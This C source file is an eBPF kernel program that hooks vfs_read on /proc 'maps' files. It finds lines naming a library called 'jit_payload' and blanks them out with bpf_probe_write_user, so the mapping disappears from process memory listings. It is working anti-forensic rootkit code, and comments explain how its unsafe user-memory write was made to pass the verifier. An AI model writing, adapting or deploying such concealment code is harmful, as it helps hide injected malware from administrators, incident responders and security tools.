#include "vmlinux.h"
#include <bpf/bpf_helpers.h>
#include <bpf/bpf_tracing.h>
#include <bpf/bpf_core_read.h>

char LICENSE[] SEC("license") = "GPL";

#define NAME_BUF_LEN    16
#define SCAN_CAP        4096
#define LINE_SCAN_MAX   256

static const char TARGET_LIB_NAME[] = "jit_payload";
#define TARGET_LEN (sizeof(TARGET_LIB_NAME) - 1)

#define ENABLE_WRITE 1

struct event {
    __u32 pid;
    __u32 offset;
    __u32 length;
};

struct {
    __uint(type, BPF_MAP_TYPE_RINGBUF);
    __uint(max_entries, 256 * 1024);
} events SEC(".maps");

struct inflight_info {
    char  name[NAME_BUF_LEN];
    __u64 buf;
};

struct {
    __uint(type, BPF_MAP_TYPE_HASH);
    __uint(max_entries, 1024);
    __type(key,   __u64);
    __type(value, struct inflight_info);
} inflight SEC(".maps");

struct {
    __uint(type, BPF_MAP_TYPE_PERCPU_ARRAY);
    __uint(max_entries, 1);
    __type(key,   __u32);
    __type(value, char[SCAN_CAP]);
} scratch SEC(".maps");

struct search_ctx {
    char  *buf;
    __u32  to_scan;
    __u32  match_off;
    __u8   found;
};

struct backscan_ctx {
    char  *buf;
    __u32  match_off;
    __u32  line_start;
    __u8   found;
};

struct fwdscan_ctx {
    char  *buf;
    __u32  match_off;
    __u32  to_scan;
    __u32  line_end;
    __u8   found;
};

struct blank_ctx {
    char  *buf;
    __u32  line_start;
    __u32  redact_len;
};

static __always_inline int name_matches(const char *p)
{
    __u64 a, ta;
    __builtin_memcpy(&a, p, 8);
    __builtin_memcpy(&ta, TARGET_LIB_NAME, 8);
    if (a != ta) return 0;
    if (p[8]  != TARGET_LIB_NAME[8])  return 0;
    if (p[9]  != TARGET_LIB_NAME[9])  return 0;
    if (p[10] != TARGET_LIB_NAME[10]) return 0;
    return 1;
}

// KEY FIX: all callbacks use __u32 i, not __u64.
// bpf_loop() passes the iteration index as a u32 — using u64 causes
// a type mismatch that confuses the verifier's bounds tracking and
// was the root cause of the remaining "R3 unbounded" failures.

static long search_cb(__u32 i, void *ctx_ptr)
{
    struct search_ctx *ctx = ctx_ptr;
    if (ctx->found)
        return 1;
    if (i + TARGET_LEN > ctx->to_scan)
        return 1;

    __u32 safe_i = i & (SCAN_CAP - 1);
    if (safe_i + TARGET_LEN > SCAN_CAP)
        return 1;

    char *p = ctx->buf + safe_i;
    if (name_matches(p)) {
        ctx->match_off = safe_i;
        ctx->found = 1;
        return 1;
    }
    return 0;
}

static long backscan_cb(__u32 i, void *ctx_ptr)
{
    struct backscan_ctx *ctx = ctx_ptr;
    if (ctx->found)
        return 1;

    __u32 step = i + 1;
    if (step > ctx->match_off)
        return 1;

    __u32 idx = (ctx->match_off - step) & (SCAN_CAP - 1);
    if (ctx->buf[idx] == '\n') {
        ctx->line_start = idx + 1;
        ctx->found = 1;
        return 1;
    }
    return 0;
}

static long fwdscan_cb(__u32 i, void *ctx_ptr)
{
    struct fwdscan_ctx *ctx = ctx_ptr;
    if (ctx->found)
        return 1;

    __u32 idx = ctx->match_off + i;
    if (idx >= ctx->to_scan)
        return 1;

    idx &= (SCAN_CAP - 1);
    if (ctx->buf[idx] == '\n') {
        ctx->line_end = idx;
        ctx->found = 1;
        return 1;
    }
    return 0;
}

static long blank_cb(__u32 i, void *ctx_ptr)
{
    struct blank_ctx *ctx = ctx_ptr;
    if (i >= ctx->redact_len)
        return 1;
    __u32 idx = (ctx->line_start + i) & (SCAN_CAP - 1);
    ctx->buf[idx] = ' ';
    return 0;
}

SEC("kprobe/vfs_read")
int BPF_KPROBE(trace_vfs_read_entry, struct file *file, char *buf,
               size_t count, loff_t *pos)
{
    struct dentry *dentry = BPF_CORE_READ(file, f_path.dentry);
    const unsigned char *name_ptr = BPF_CORE_READ(dentry, d_name.name);

    char name_buf[NAME_BUF_LEN];
    long name_len = bpf_probe_read_kernel_str(name_buf, sizeof(name_buf),
                                               name_ptr);
    if (name_len < 0)
        return 0;

    if (__builtin_memcmp(name_buf, "maps", 5) != 0)
        return 0;

    struct inflight_info info = {};
    __builtin_memcpy(info.name, name_buf, sizeof(info.name));
    info.buf = (__u64)(long)buf;

    __u64 pid_tgid = bpf_get_current_pid_tgid();
    bpf_map_update_elem(&inflight, &pid_tgid, &info, BPF_ANY);
    return 0;
}

SEC("kretprobe/vfs_read")
int BPF_KRETPROBE(trace_vfs_read_exit, ssize_t ret)
{
    __u64 pid_tgid = bpf_get_current_pid_tgid();

    struct inflight_info *info = bpf_map_lookup_elem(&inflight, &pid_tgid);
    if (!info)
        return 0;

    if (ret <= 0) {
        bpf_map_delete_elem(&inflight, &pid_tgid);
        return 0;
    }

    __u32 zero = 0;
    char *buf = bpf_map_lookup_elem(&scratch, &zero);
    if (!buf) {
        bpf_map_delete_elem(&inflight, &pid_tgid);
        return 0;
    }

    __u32 to_scan = ((__u32)ret) & (SCAN_CAP - 1);
    if (to_scan == 0) {
        bpf_map_delete_elem(&inflight, &pid_tgid);
        return 0;
    }

    if (bpf_probe_read_user(buf, to_scan,
                             (void *)(long)info->buf) < 0) {
        bpf_map_delete_elem(&inflight, &pid_tgid);
        return 0;
    }

    struct search_ctx sctx = {
        .buf       = buf,
        .to_scan   = to_scan,
        .match_off = 0,
        .found     = 0,
    };
    bpf_loop(SCAN_CAP, search_cb, &sctx, 0);

    if (!sctx.found) {
        bpf_map_delete_elem(&inflight, &pid_tgid);
        return 0;
    }

    struct backscan_ctx bctx = {
        .buf        = buf,
        .match_off  = sctx.match_off,
        .line_start = 0,
        .found      = 0,
    };
    bpf_loop(LINE_SCAN_MAX, backscan_cb, &bctx, 0);

    struct fwdscan_ctx fctx = {
        .buf       = buf,
        .match_off = sctx.match_off,
        .to_scan   = to_scan,
        .line_end  = to_scan,
        .found     = 0,
    };
    bpf_loop(LINE_SCAN_MAX, fwdscan_cb, &fctx, 0);

    __u32 line_start = bctx.line_start;
    __u32 line_end   = fctx.line_end;

    if (line_end <= line_start ||
        (line_end - line_start) > LINE_SCAN_MAX) {
        bpf_map_delete_elem(&inflight, &pid_tgid);
        return 0;
    }

    // AND-mask immediately after subtraction — the verifier loses the
    // proof that (line_end - line_start) is non-negative by the time it
    // reaches bpf_probe_write_user's size argument (R3 min negative).
    // Masking with (LINE_SCAN_MAX - 1) = 255 forces umin=0, umax=255,
    // which the verifier accepts as a valid size unconditionally.
    __u32 redact_len = (line_end - line_start) & (LINE_SCAN_MAX - 1);

#if ENABLE_WRITE
    if (redact_len == 0) {
        bpf_map_delete_elem(&inflight, &pid_tgid);
        return 0;
    }

    __u32 safe_start = line_start & (SCAN_CAP - 1);

    // Verify safe_start + redact_len doesn't exceed scratch buffer.
    if (safe_start + redact_len > SCAN_CAP) {
        bpf_map_delete_elem(&inflight, &pid_tgid);
        return 0;
    }

    // Use a stack-allocated spaces buffer as the write source — this
    // completely sidesteps the map_value bounds problem. The verifier
    // can trivially prove a fixed-size stack array is valid, with no
    // dependency on safe_start, redact_len, or any map pointer state
    // that might have been invalidated by bpf_loop() helper calls.
    // 256 bytes on the BPF stack is within the 512-byte limit.
    char spaces[256] = {};
    // Fill with spaces using a pragma-unrolled loop (compile-time constant).
    #pragma clang loop unroll(full)
    for (int s = 0; s < 256; s++)
        spaces[s] = ' ';

    // Clamp redact_len to array size — compile-time-constant upper bound
    // the verifier can reason about directly without any map pointer math.
    __u32 write_len = redact_len < 256 ? redact_len : 255;
    if (write_len == 0) {
        bpf_map_delete_elem(&inflight, &pid_tgid);
        return 0;
    }

    bpf_probe_write_user(
        (void *)(long)(info->buf + safe_start),
        spaces,
        write_len);
#endif

    struct event *e = bpf_ringbuf_reserve(&events, sizeof(*e), 0);
    if (e) {
        e->pid    = (__u32)(pid_tgid >> 32);
        e->offset = line_start;
        e->length = redact_len;
        bpf_ringbuf_submit(e, 0);
    }

    bpf_map_delete_elem(&inflight, &pid_tgid);
    return 0;
}